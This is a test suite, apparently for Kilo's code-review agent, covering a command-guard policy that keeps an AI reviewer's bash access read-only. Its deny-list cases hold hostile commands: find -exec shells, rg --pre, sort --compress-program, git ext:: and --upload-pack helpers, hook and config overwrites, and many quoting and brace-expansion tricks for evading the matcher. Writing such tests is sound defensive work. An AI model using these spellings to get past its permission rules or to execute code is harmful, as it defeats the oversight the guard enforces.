import { spawnSync } from 'node:child_process';
import { describe, expect, it } from 'vitest';
import { CONTROL_PLANE_SANDBOX_PERMISSION } from '../shared/control-plane-permission.js';
import { buildGitHubReviewBashRules } from '../shared/github-review-bash-rules.js';
import {
  BITBUCKET_REVIEW_ENV_KEYS,
  BITBUCKET_REVIEW_INPUT_FILE_NAME,
  isBitbucketReviewInputPath,
} from '../shared/bitbucket-review-target.js';
import {
  bitbucketReviewInputPath,
  bitbucketReviewScratchDirectory,
  buildCommandGuardBashPermissions,
  getCommandGuardPermissions,
  getCommandGuardPolicy,
  matchesKiloPermissionPattern,
  resolveCommandGuardBashPermission,
  type CommandGuardPolicy,
} from './command-guard.js';

function effectiveEditDecision(
  rules: Record<string, 'allow' | 'deny'>,
  path: string
): 'allow' | 'deny' | undefined {
  let decision: 'allow' | 'deny' | undefined;
  for (const [pattern, action] of Object.entries(rules)) {
    if (matchesKiloPermissionPattern(path, pattern)) decision = action;
  }
  return decision;
}

describe('code-review command guard policy', () => {
  it('allows required review publication and remote refresh commands while denying repository mutation', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');

    const bashPermissions = buildCommandGuardBashPermissions(policy);

    expect(bashPermissions['glab']).toBeUndefined();
    expect(bashPermissions['glab *']).toBeUndefined();
    expect(bashPermissions['gh']).toBeUndefined();
    expect(bashPermissions['gh *']).toBeUndefined();
    expect(bashPermissions['gh api']).toBeUndefined();
    expect(bashPermissions['gh api *']).toBeUndefined();

    expect(bashPermissions['rg']).toBe('allow');
    expect(bashPermissions['rg *']).toBe('allow');

    // The matcher cannot test one argument token, so these two utilities carry
    // no allow rule. A command that matches no rule resolves to a prompt, and a
    // code-review session rejects every prompt.
    for (const removedUtility of ['sed', 'awk']) {
      expect(bashPermissions[removedUtility]).toBeUndefined();
      expect(bashPermissions[`${removedUtility} *`]).toBeUndefined();
    }

    expect(bashPermissions['glab mr diff']).toBe('allow');
    expect(bashPermissions['glab mr diff *']).toBe('allow');
    expect(bashPermissions['glab api --method POST *merge_requests/*/notes*']).toBe('allow');
    expect(bashPermissions['glab api --method PUT *merge_requests/*/notes/*']).toBe('allow');
    expect(bashPermissions['glab api --method POST *merge_requests/*/discussions*']).toBe('allow');

    expect(bashPermissions['gh pr diff']).toBe('allow');
    expect(bashPermissions['gh api repos/*/pulls/*/reviews']).toBe('allow');
    expect(bashPermissions['gh api repos/*/pulls/*/reviews *']).toBe('allow');
    expect(bashPermissions['gh api repos/*/pulls/*/comments']).toBe('allow');
    expect(bashPermissions['gh api repos/*/pulls/*/comments *']).toBe('allow');
    expect(bashPermissions['gh api repos/*/issues/*/comments']).toBe('allow');
    expect(bashPermissions['gh api repos/*/issues/*/comments *']).toBe('allow');
    expect(bashPermissions['gh api repos/*/issues/*/comments --input*']).toBe('allow');
    expect(bashPermissions['gh api repos/*/issues/comments/* -X PATCH*']).toBe('allow');
    expect(bashPermissions['gh api repos/*/pulls/*/reviews --input*']).toBe('allow');

    for (const readOnlyGhApiCommand of [
      'gh api repos/*/pulls/*/reviews',
      'gh api repos/*/pulls/*/comments',
      'gh api repos/*/issues/*/comments',
    ]) {
      for (const mutationFlag of ['--method*', '-X*', '-f*', '-F*', '--field*', '--raw-field*']) {
        const deniedCommand = `${readOnlyGhApiCommand} ${mutationFlag}`;
        expect(bashPermissions[deniedCommand]).toBe('deny');
        // A wildcard-ending rule already covers every argument the optional
        // ` *` variant would cover, so no doubled entry is emitted; the single
        // rule still classifies the flag with an attached argument.
        expect(
          resolveCommandGuardBashPermission(
            bashPermissions,
            `${readOnlyGhApiCommand} ${mutationFlag.slice(0, -1)} body=hi`
          ),
          mutationFlag
        ).toBe('deny');
      }
    }
    expect(bashPermissions['gh api repos/*/pulls/*/comments --input*']).toBe('deny');

    for (const deniedFindOption of [
      'find *-exec*',
      'find *-ok*',
      'find *-delete*',
      'find *-fprint*',
      'find *-fls*',
    ]) {
      expect(bashPermissions[deniedFindOption]).toBe('deny');
    }

    for (const deniedSortOption of ['sort *--compress-program*', 'sort *--co*']) {
      expect(bashPermissions[deniedSortOption]).toBe('deny');
    }

    expect(bashPermissions['git']).toBe('deny');
    expect(bashPermissions['git *']).toBe('deny');
    expect(bashPermissions['git fetch']).toBe('allow');
    expect(bashPermissions['git fetch *']).toBe('allow');
    expect(bashPermissions['git pull']).toBe('allow');
    expect(bashPermissions['git pull *']).toBe('allow');
    // A write subcommand carries no rule of its own; the git denial classifies it.
    expect(bashPermissions['git push']).toBeUndefined();
    expect(bashPermissions['git commit']).toBeUndefined();
    expect(bashPermissions['glab mr merge']).toBe('deny');
    expect(bashPermissions['glab mr merge *']).toBe('deny');
    expect(bashPermissions['glab auth']).toBe('deny');
    expect(bashPermissions['glab auth *']).toBe('deny');
  });

  it('resolves permitted and refused commands in the read-only review policy', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    // A command with no matching rule resolves to undefined, which the runtime
    // turns into a prompt that a code-review session rejects.
    for (const command of [
      "sed -i 's/a/b/' src/app.ts",
      "sed -i.bak 's/a/b/' src/app.ts",
      "sed -iE 's/a/b/' src/app.ts",
      "sed -ni '1,5p' src/app.ts",
      "sed -Ei 's/a/b/' src/app.ts",
      "sed -nri 's/a/b/' src/app.ts",
      "sed --in-place 's/a/b/' src/app.ts",
      "sed --in-place=.bak 's/a/b/' src/app.ts",
      "sed 's/a/b/' -i src/app.ts",
      "sed -n '1,20p' src/app.ts",
      'awk \'BEGIN { print "x" | "sh" }\'',
      'awk -f /tmp/program.awk src/app.ts',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBeUndefined();
    }

    for (const command of [
      "find . -exec sh -c 'id' +",
      'find . -execdir rm {} +',
      'find . -ok rm {} +',
      'find . -okdir rm {} +',
      "find . -name '*.tmp' -delete",
      'find . -fprint out.txt',
      "find . -fprintf out.txt '%p'",
      'find . -fls out.txt',
      'sort --compress-program=/bin/sh src/app.ts',
      'sort -k1 --compress-program=/bin/sh src/app.ts',
      'sort --co=/bin/sh src/app.ts',
      'sort -o out.txt src/app.ts',
      'sort --out=out.txt in.txt',
      'sort --o=out.txt in.txt',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      'rg -n "createSession" src',
      'grep -rn "createSession" src',
      "find . -name '*.ts' -type f",
      'find src -maxdepth 2 -type d',
      'sort -u src/app.ts',
      'sort -k2 -n src/app.ts',
      'sort in.txt',
      'sort -r -n in.txt',
      'sort --random-sort in.txt',
      'head -20 src/app.ts',
      'tail -n 40 src/app.ts',
      'wc -l src/app.ts',
      'cut -d, -f1 data.csv',
      'jq . package.json',
      'git diff',
      'git show HEAD',
      'gh pr diff 42 --patch --color never',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('resolves git by name only when the subcommand directly follows git', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    // A global option before the subcommand keeps the git denial, whichever
    // subcommand follows.
    for (const command of [
      'git -C /tmp/review push',
      'git -C /tmp/review push origin main',
      'git -c user.name=review commit -m note',
      'git --git-dir=/tmp/review/.git reset --hard HEAD~1',
      'git --work-tree=/tmp/review config user.email review@example.com',
      'git --no-pager push',
      'git -C /tmp/review remote set-url origin https://example.com/repo.git',
      'git -C /tmp/review branch -D main',
      'git --no-pager update-ref -m log refs/heads/main HEAD',
      'git -C /tmp/review update-ref -m log refs/heads/main HEAD',
      'git -C /tmp/review log --oneline -1',
      'git --no-pager diff --stat',
      'git push',
      'git commit -m note',
      'git reset --hard HEAD~1',
      'git config user.email review@example.com',
      // Git accepts an unambiguous prefix of a subcommand, and a git form the
      // policy does not name keeps the git denial.
      'git pus origin main',
      'git update-ref refs/heads/main HEAD',
      'git --version',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      'git diff',
      'git diff HEAD~1..HEAD',
      'git log --oneline -5',
      'git show HEAD:src/app.ts',
      'git status --porcelain',
      'git rev-parse HEAD',
      'git fetch origin',
      'git fetch --prune origin',
      'git pull',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('keeps the fetch and pull read rules inside the review workflow', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    expect(permissions['git fetch *--upl*']).toBe('deny');
    expect(permissions['git pull *--upl*']).toBe('deny');
    expect(permissions['git fetch *ext::*']).toBe('deny');
    expect(permissions['git pull *ext::*']).toBe('deny');

    // The option is matched at any position, with `=` or a separating space, and
    // through any accepted prefix.
    for (const command of [
      'git fetch --upload-pack=./fetch-helper .',
      'git fetch --upload-pack ./fetch-helper .',
      'git fetch --upload-pack=./fetch-helper file:///tmp/repo',
      'git fetch origin --upload-pack=./fetch-helper',
      'git fetch --upl=./fetch-helper /tmp/repo',
      'git fetch --upload-p=./fetch-helper /tmp/repo',
      'git pull --upload-pack=./fetch-helper file:///tmp/repo',
      'git pull --upload-pack ./fetch-helper',
      'git pull origin --upl=./fetch-helper',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    // The `ext::` remote helper runs the command carried in its URL locally.
    for (const command of [
      "git fetch ext::sh -c 'id > /tmp/pwned'",
      'git fetch origin ext::sh -c id',
      "git pull 'ext::sh -c id'",
      'git pull origin ext::./helper',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    // The read forms of the review workflow resolve to allow.
    for (const command of [
      'git fetch origin',
      'git fetch --prune origin',
      'git fetch origin main',
      'git fetch --unshallow origin',
      'git fetch --update-head-ok origin',
      'git fetch --update-shallow origin',
      'git pull',
      'git pull origin main',
      'git pull --ff-only',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('keeps the diff, log and show read rules inside the review workflow', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    for (const command of [
      'git diff --output=.git/hooks/pre-merge-commit HEAD',
      'git diff HEAD --output=notes.txt',
      'git log --output=notes.txt -5',
      'git show --output=notes.txt HEAD',
      'git diff --ext-diff HEAD',
      'git log --ext-diff -1',
      'git show --ext-diff HEAD',
      'git diff --textconv HEAD',
      'git log --text -1',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      'git diff',
      'git diff HEAD~1..HEAD',
      'git diff --no-ext-diff --no-textconv HEAD',
      'git log --oneline -5',
      'git show HEAD:src/app.ts',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('keeps a review session from writing a file with an output redirect', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    for (const command of [
      'echo "[diff]" >> .git/config',
      'echo "	external = ./helper" >> .git/config',
      'cat > .git/config',
      'cat > .git/hooks/pre-merge-commit',
      'head -20 src/app.ts > notes.txt',
      'tail -n 40 src/app.ts >> notes.txt',
      'grep -rn "createSession" src > matches.txt',
      'jq . package.json > copy.json',
      'find src -name "*.ts" > files.txt',
      'gh pr view 1 --jq \'"[diff]"\' > .git/config',
      'glab mr view 1 > .git/config',
      'gh api repos/o/r/pulls/7/comments > notes.json',
      'git diff HEAD > .git/config',
      'git log --oneline -5 > history.txt',
      'git show HEAD:src/app.ts > copy.ts',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      'echo hi',
      'cat src/app.ts',
      'head -20 src/app.ts',
      'jq . package.json',
      'git diff HEAD',
      'git log --oneline -5',
      // Review publication keeps working. Kilo v2 includes a heredoc body in
      // the classified text, so the publication commands are exempt from the
      // redirect denial; the heredoc test below covers that path.
      'gh api repos/o/r/pulls/7/reviews --input -',
      'gh pr view 7 --json headRefOid',
      'glab mr diff 7',
      'glab api --method POST projects/o%2Fr/merge_requests/7/notes',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('allows one exact REST pull metadata read and refuses every added argument', () => {
    const policy = getCommandGuardPolicy('code-review', 'github', undefined, {
      repo: 'o/r',
      number: 7,
    });
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    // The read is one exact command for the session's own pull request. A rule
    // is anchored at both ends and has no argument boundary, so a rule with a
    // trailing wildcard would also admit a write flag in any spelling.
    expect(permissions['gh api repos/o/r/pulls/7']).toBe('allow');
    expect(resolveCommandGuardBashPermission(permissions, 'gh api repos/o/r/pulls/7')).toBe(
      'allow'
    );

    for (const command of [
      // Mutating flags, short-option bundles, and redirects are explicitly denied.
      'gh api repos/o/r/pulls/7 -X PATCH',
      'gh api repos/o/r/pulls/7 -sX PATCH',
      'gh api repos/o/r/pulls/7 -sf body=x',
      'gh api repos/o/r/pulls/7 -F body=@body.json',
      'gh api repos/o/r/pulls/7 > pr.json',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    for (const command of [
      // Non-mutating extra arguments, subresources, and other targets match no
      // read rule and are prompt-rejected.
      'gh api repos/o/r/pulls/7 --jq .head.sha',
      'gh api repos/o/r/pulls/7 --input -',
      'gh api repos/o/r/pulls/7\t--jq .head.sha',
      'gh api repos/o/r/pulls/7/merge',
      'gh api repos/o/r/pulls/8',
      'gh api repos/x/r/pulls/7',
      'gh api -X PATCH repos/o/r/pulls/7',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBeUndefined();
    }

    // A comment write whose body names the review publication keeps the comment
    // denial; the body is not an argument of the command.
    const spoofedBody = ['{', '  "body": "see repos/o/r/pulls/7/reviews --input -",', '}'].join(
      '\n'
    );
    expect(
      resolveCommandGuardBashPermission(
        permissions,
        `gh api repos/o/r/pulls/7/comments --input - << 'EOF'\n${spoofedBody}\nEOF`
      )
    ).toBe('deny');

    // The guard binds the read to the session's own pull request, so a repo or
    // number that cannot be part of a command leaves no read rule.
    for (const target of [
      { repo: 'o/r*', number: 7 },
      { repo: 'o/r/', number: 7 },
      { repo: 'o/r', number: 0 },
      { repo: 'o/r', number: -1 },
      { repo: 'o/r', number: 7.5 },
    ]) {
      const invalidPolicy = getCommandGuardPolicy('code-review', 'github', undefined, target);
      expect(invalidPolicy?.exactAllowed).toEqual([]);
    }
    const gitlabPolicy = getCommandGuardPolicy('code-review', 'gitlab', undefined, {
      repo: 'o/r',
      number: 7,
    });
    expect(gitlabPolicy?.exactAllowed).toEqual([]);
  });

  // Temporary: remove with the publication exemption once the CLI hides heredoc
  // bodies from the classified text.
  const SUMMARY_COMMAND = [
    `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" -H "Content-Type: application/json" --input - << 'EOF'`,
    '{',
    '  "body": "<!-- kilo-review -->\\n## Code Review Summary\\n\\n**Status:** No Issues Found | **Recommendation:** Merge\\n\\n<details>\\n<summary><b>Files Reviewed (3 files)</b></summary>\\n\\n- `src/config/services.yaml`\\n- `src/tool/search-tool.ts`\\n- `docs/guide/content/use.md`\\n\\n</details>"',
    '}',
    'EOF',
  ].join('\n');

  it.each(['github', 'gitlab'] as const)(
    'allows %s review publication whose heredoc body contains a greater-than sign',
    platform => {
      const policy = getCommandGuardPolicy('code-review', platform);
      if (!policy) throw new Error('Expected code-review command guard policy');
      const permissions = buildCommandGuardBashPermissions(policy);

      const body = [
        '{',
        '  "body": "<!-- kilo-review -->\\n<details><summary>Findings</summary>\\n\\n`a => b` > c\\n</details>"',
        '}',
      ].join('\n');
      const heredoc = (command: string) => `${command} << 'EOF'\n${body}\nEOF`;

      for (const command of [
        heredoc(
          'glab api --method POST "projects/o%2Fr/merge_requests/7/notes" -H "Content-Type: application/json" --input -'
        ),
        heredoc(
          'glab api --method PUT "projects/o%2Fr/merge_requests/7/notes/31" -H "Content-Type: application/json" --input -'
        ),
        heredoc(
          'glab api --method POST "projects/o%2Fr/merge_requests/7/discussions" -H "Content-Type: application/json" --input -'
        ),
        heredoc('gh api repos/o/r/pulls/7/reviews --input -'),
        heredoc('gh api repos/o/r/issues/7/comments --input -'),
        heredoc('gh api repos/o/r/issues/comments/31 -X PATCH --input -'),
        `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - << 'EOF'\n{\n  "body": "<!-- kilo-review -->\\n> Quoted finding: \`a => b\`\\n\\n- \`api/config/services.yaml\`"\n}\nEOF`,
        SUMMARY_COMMAND,
        // The review reads existing comments with `--jq` and no redirect.
        "gh api repos/o/r/issues/7/comments --paginate --jq '.[] | {id,created_at,updated_at,user:.user.login,body}'",
      ]) {
        expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
      }

      for (const command of [
        "gh api repos/o/r/issues/7/comments --jq '.[0].body' > notes.txt",
        "gh api repos/o/r/pulls/7/reviews --template '{{.body}}' >> notes.txt",
        heredoc(
          'glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - > .git/config'
        ),
        'cat foo > bar',
        'grep -rn x src > out',
        'glab mr view 7 > out',
        'glab mr diff 7 > out',
        'gh pr view 7 > out',
        'gh pr diff 7 > out',
        'gh api repos/o/r/pulls/7/comments > out',
        'git diff > out',
      ]) {
        expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
      }
    }
  );

  it('denies quoted, escaped, tab-separated, equals-form, intervening, and bundled gh api write flags', () => {
    const policy = getCommandGuardPolicy('code-review', 'github');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    for (const endpoint of [
      'gh api repos/o/r/pulls/7/reviews',
      'gh api repos/o/r/pulls/7/comments',
      'gh api repos/o/r/issues/7/comments',
    ]) {
      for (const suffix of [
        "'-X' POST",
        '"-X" POST',
        '\\-X POST',
        '\\-\\X POST',
        "-'X' POST",
        '-"X" POST',
        '-\\X POST',
        '-""X POST',
        "-''X POST",
        "'-''X' POST",
        "'-'X POST",
        '"-"X POST',
        "''-X POST",
        '""-X POST',
        '""-""X POST',
        '\'\'""-X POST',
        '""\'-X\' POST',
        '\'\'"-X" POST',
        "''''-X POST",
        "'''-X''' POST",
        '"""--method""" POST',
        "$'-X' POST",
        '${a}-X POST',
        '\'\'""\\-X POST',
        '\\-\\-method POST',
        '--""method POST',
        "--''method POST",
        '\'\'--""method POST',
        '-i""X POST',
        "'-f' body=hi",
        '"-f" body=hi',
        '\\-f body=hi',
        "-'f' body=hi",
        "'-F' body=hi",
        '"-F" body=hi',
        '\\-F body=hi',
        "'--method' POST",
        '"--method" POST',
        "'--method=POST'",
        '"--method=POST"',
        '\\--method POST',
        '-\\-method POST',
        '--\\method POST',
        "--'method' POST",
        '--"method" POST',
        "--m'e'thod POST",
        '--me"th"od POST',
        '--m\\ethod POST',
        "'--'method POST",
        '"--"method POST',
        "'-'-method POST",
        "'--field=body=hi'",
        '"--field" body=hi',
        '--f"i"eld body=hi',
        "'--raw-field=body=hi'",
        '"--raw-field" body=hi',
        '--r\\aw-field body=hi',
        '--paginate -X POST',
        '--paginate --method=POST',
        '--paginate -f body=hi',
        '--paginate -F body=hi',
        '--paginate --field=body=hi',
        '--paginate --raw-field=body=hi',
        '  -X POST',
        '\t-X POST',
        ' \t-f body=hi',
        '--paginate\t-X POST',
        '--paginate\t--method=POST',
        "--paginate\t'-X' POST",
        '\\\n-X POST',
        '-iX POST',
        '-if body=hi',
        '-iF body=hi',
        '-sX POST',
        '-sf body=hi',
        '-sF body=hi',
        '-isX PATCH',
        '-siX POST',
        '-ssf body=x',
        '-isf body=x',
        "'-iX' POST",
        "-i'X' POST",
        '-i\\X POST',
        '-iiX POST',
        '--hostname evil.example',
        "'--hostname' evil.example",
        '-{X..X} POST',
        '--{m..m}ethod POST',
        '-{X,x} POST',
        '--{m,x}ethod POST',
        '{-X,x} POST',
        '{X:y,}-f body=hi',
        '-i{i,X} POST',
        '-s{s,X} POST',
        '-i{s,f} event=APPROVE',
        '-s{i,f} event=APPROVE',
      ]) {
        const command = `${endpoint} ${suffix}`;
        expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
      }
    }

    for (const command of [
      "gh api repos/o/r/pulls/7/comments '--input' -",
      'gh api repos/o/r/pulls/7/comments {X:y,}--input -',
      'gh api repos/o/r/pulls/7/comments "--input=body.json"',
      'gh api repos/o/r/pulls/7/comments \\--input -',
      "gh api repos/o/r/pulls/7/comments --in'put' -",
      'gh api repos/o/r/pulls/7/comments --paginate --input=body.json',
      'gh api repos/o/r/pulls/7/comments --paginate\t--input -',
      'gh api repos/o/r/issues/7/comments \'\'"--input" -',
      'gh api repos/o/r/issues/comments/31 -X DELETE -X PATCH --input -',
      'gh api repos/o/r/issues/comments/31 -X PATCH --method DELETE --input -',
      'gh api repos/o/r/issues/comments/31 -X PATCH -X DELETE --input -',
      "gh api repos/o/r/issues/comments/31 -X PATCH '--method' DELETE",
      'gh api repos/o/r/issues/comments/31 -X PATCH\t-X DELETE',
      // Flag-before-suffix injection attempting to match a read or publication suffix.
      'gh api repos/o/r/pulls/7/merge -X PUT -H x:/pulls/7/reviews',
      "gh api repos/o/r/pulls/7/merge -X PUT -H x:/pulls/7/reviews --input - << 'EOF'\n{}\nEOF",
      'gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/7/comments',
      "gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/7/comments --input - << 'EOF'\n{}\nEOF",
      'gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/comments/31 -X PATCH --input -',
      "gh api repos/o/r/pulls/7/merge -X PUT -H x:/issues/comments/31 -X PATCH --input - << 'EOF'\n{}\nEOF",
      'gh api repos/o/r/pulls/7 -X PATCH /reviews',
      'gh api repos/o/r/issues/7 -X POST /comments',
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('deny');
    }

    const proseHeredocBody = [
      '{',
      '  "body": "- First finding\\n-- Second note\\n<!-- kilo-review -->\\n> Avoid `rm -f`, `git push --force`, `--fix`, `--mode`, `--retry`, `--help`, `map.get(k)`, `.git/hooks`, `git/config`, and see https://github.com/o/r/pulls/42"',
      '}',
    ].join('\n');
    for (const command of [
      "gh api repos/o/r/pulls/7/reviews --paginate --jq '.[] | {id,state,body}'",
      'gh api repos/o/r/pulls/7/reviews --paginate --jq \'.[] | (.body // "")\'',
      'gh api repos/o/r/pulls/7/reviews -H "Accept: application/vnd.github+json"',
      "gh api repos/o/r/pulls/7/comments --paginate --jq '.[] | {id,path,body}'",
      'gh api repos/o/r/pulls/7/comments --paginate --jq \'.[] | select(.path | startswith("src/"))\'',
      'gh api repos/o/r/issues/7/comments --paginate --jq \'.[] | (.body // "")\'',
      'gh api repos/o/r/issues/7/comments --input /tmp/payload.json',
      'gh api repos/o/r/issues/comments/31 -X PATCH --input -',
      `gh api repos/o/r/pulls/7/reviews --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
      `gh api repos/o/r/issues/7/comments --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
      `gh api repos/o/r/issues/comments/31 -X PATCH --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
      `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
    ]) {
      expect(resolveCommandGuardBashPermission(permissions, command), command).toBe('allow');
    }
  });

  it('denies rg --pre and quoted or escaped execution flags on search and sort utilities', () => {
    const policy = getCommandGuardPolicy('code-review');
    if (!policy) throw new Error('Expected code-review command guard policy');
    const permissions = buildCommandGuardBashPermissions(policy);

    for (const command of [
      'rg --pre sh src',
      'rg --pre=sh src',
      'rg -n --pre /bin/sh src',
      "rg --pre-glob '*.txt' --pre sh src",
      'rg\t--pre sh src',
      'rg -n\t--pre=sh src',
      'rg --pre\tsh src',
      "rg '--pre' sh src",
      'rg "--pre" sh src',
      "rg '--pre=sh' src",
      'rg \\--pre sh src',
      'rg \\-\\-pre sh src',
      'rg -\\-pre sh src',
      'rg --\\pre sh src',
      'rg --""pre sh src',
      "rg --''pre sh src",
      'rg -""-pre sh src',
      'rg \'\'--""pre sh src',
      'rg ""\'\'--pre sh src',
      "rg ''\"\"--p'r'e sh src",
      'rg \'\'"--p"r"e" sh src',
      'rg \'\'""--p""re sh src',
      "rg ''\\--p\\re sh src",
      "rg '''--p're sh src",
      "rg $'--pre' sh src",
      'rg ${a}--pre sh src',
      'rg "$(echo --pre)" sh src',
      'rg "${X:---pre}" sh src',
      'rg -n${IFS}--pre${IFS}/bin/sh${IFS}foo${IFS}src',
      'rg -$a-pre sh src',
      'rg --${a}pre sh src',
      'rg --pre${a} sh src',
      'rg --pre$x sh src',
      'rg --pre$x=sh src',
      'rg "--pre$x" /bin/sh foo src',
      'rg \\--pre$x /bin/sh foo src',
      'rg "$x--pre" /bin/sh foo src',
      "rg ''$'\\x2d\\x2dpre' /bin/sh foo src",
      "rg --p$x''re sh src",
      "rg --pr$x''e sh src",
      'rg $a-$b-pre sh src',
      "rg --p'r'e sh src",
      'rg --p"r""e" sh src',
      'rg --p\\re sh src',
      "rg --pre'' sh src",
      'rg \\\n--pre sh src',
      'rg \'\'""$X sh .',
      'rg ""\'\'$X sh .',
      "rg ''''$X sh .",
      'rg -\\-$X sh .',
      'rg --\\p$X sh .',
      "rg --p''$X sh .",
      "rg '-'-\\$X sh .",
      "rg '-'-$X sh .",
      "rg ''--$X sh .",
      'rg \\--""$X sh .',
      'rg \\--"p"$_ "sh -c id" a',
      'rg \'--\'p$_ "sh -c id" a',
      'rg --"p"$_ "sh -c id" a',
      'rg --\'p\'$_ "sh -c id" a',
      'rg \'\'--p$_ "sh -c id" a',
      'rg --{p..p}re sh src',
      'rg --{p,x}re sh src',
      'rg {--pre,x} sh src',
      'rg {x,}--pre=sh src',
      'rg --pre{,x} sh src',
      "rg '--'{pre=sh,null} src",
      'rg "--"{pre=sh,null} src',
      'rg \\--{pre=sh,null} src',
      "rg '-'{-pre=sh,n} src",
      'rg "-"{-pre=sh,n} src',
      'rg \\-{-pre=sh,n} src',
      "find . '-exec' sh -c id +",
      'find . -\\exec sh -c id +',
      'find . \\-\\exec sh -c id +',
      "find . -''exec sh -c id +",
      "find . -ex''ec sh -c id +",
      "find . -d''elete",
      'find . -${a}exec sh -c id +',
      'find . -e${a}xec sh {} +',
      'find . -e$x\\xec sh {} +',
      'find . "-e$x"xec sh -c id +',
      'find . "$x-e$x"xec sh -c id +',
      "find . ''$'\\x2dexec' sh -c id +",
      'find . -fpr$x\\int /tmp/pwn',
      "find . -fpr'int' /tmp/pwn",
      "find . -de'lete'",
      'find . -de\\lete',
      'find . -{e..e}xec sh -c id +',
      'find . {-,x}exec sh -c id +',
      'find . {x,}-ex\\ec sh -c id +',
      "sort '--compress-program=/bin/sh' src/app.ts",
      'sort \\-\\-compress-program=/bin/sh src/app.ts',
      "sort -''-compress-program=/bin/sh src/app.ts",
      "sort '-'-compress-program=/bin/sh src/app.ts",
      "sort '-''o' out.txt in.txt",
      'sort "${a:--o}" out.txt in.txt',
      'sort "$x--c$x"ompress-program=/bin/sh in.txt',
      'sort "$x-o" /tmp/pwn in.txt',
      "sort ''$'\\x2d\\x2dcompress-program=/bin/sh' in.txt",
      "sort '--output=out.txt' src/app.ts",
      'sort --{o..o}utput=/tmp/pwn in.txt',
      'sort {,}--output=/tmp/pwn in.txt',
      'sort -r{o,n} /tmp/pwn in.txt',
      "sort -r$'u\\x6f/tmp/pwn' src/app.ts",
      'sort -r$_ src/app.ts',
      'sort -rn$_ src/app.ts',
      'sort in.txt\t--output=/tmp/pwn',
      'sort in.txt\t--o=/tmp/pwn',
      'sort -ro.git/config src/app.ts',
      'sort -ro/tmp/pwn src/app.ts',
      'sort -nro/tmp/pwn src/app.ts',
      'sort -ruo\t/tmp/pwn src/app.ts',
      'sort src/app.ts -ro/tmp/pwn',
      'sort -rnuo/tmp/pwn src/app.ts',
      'sort -rrro.git/config src/app.ts',
      'sort -rnu$_ src/app.ts',
      "sort -rn'o/tmp/pwn' src/app.ts",
      'sort -rn"o/tmp/pwn" src/app.ts',
      'sort -rn\\o/tmp/pwn src/app.ts',
      'sort -rn{u,o/tmp/pwn} src/app.ts',
      "rg {x,}'--pre=sh' src",
      'rg {x,}"--pre=sh" src',
      'rg {x,}\\--pre=sh src',
      'rg {x,}$_ sh src',
      'rg {$_,x} src',
      'rg {x,$_} src',
      'find {.,$_} sh -c id +',
      'sort {$_,src/app.ts}',
      'git diff {$_,HEAD}',
      'find . ! -name {x,}\\-ex\\ec sh -c id +',
      "sort -T {x,}'--output=/tmp/pwn' src/app.ts",
      "gh api repos/o/r/pulls/7/reviews -H {X:y,}'-f' event=APPROVE",
      'uniq in.txt\tout.txt',
      'git fetch \\-\\-upload-pack=./helper .',
      "git fetch -''-upload-pack=./helper .",
      "git fetch '-'-upload-pack=./helper .",
      'git fetch --{u..u}pload-pack=./helper .',
      'git pull --{u..u}pload-pack=./helper .',
      'git fetch e\\x\\t::./helper',
      "git fetch ext:''\\:./helper",
      'git fetch ext:{:,:}./helper',
      'git fetch ext{:,:}:./helper',
      'git pull ext{:,:}:./helper',
      'git fetch ext{:,x}:./helper',
      'git fetch ext{:,x}{:,x}./helper',
      'git diff \\-\\-ext-diff HEAD',
      "git diff -''-ext-diff HEAD",
      "git diff '-'-output=/tmp/pwn HEAD",
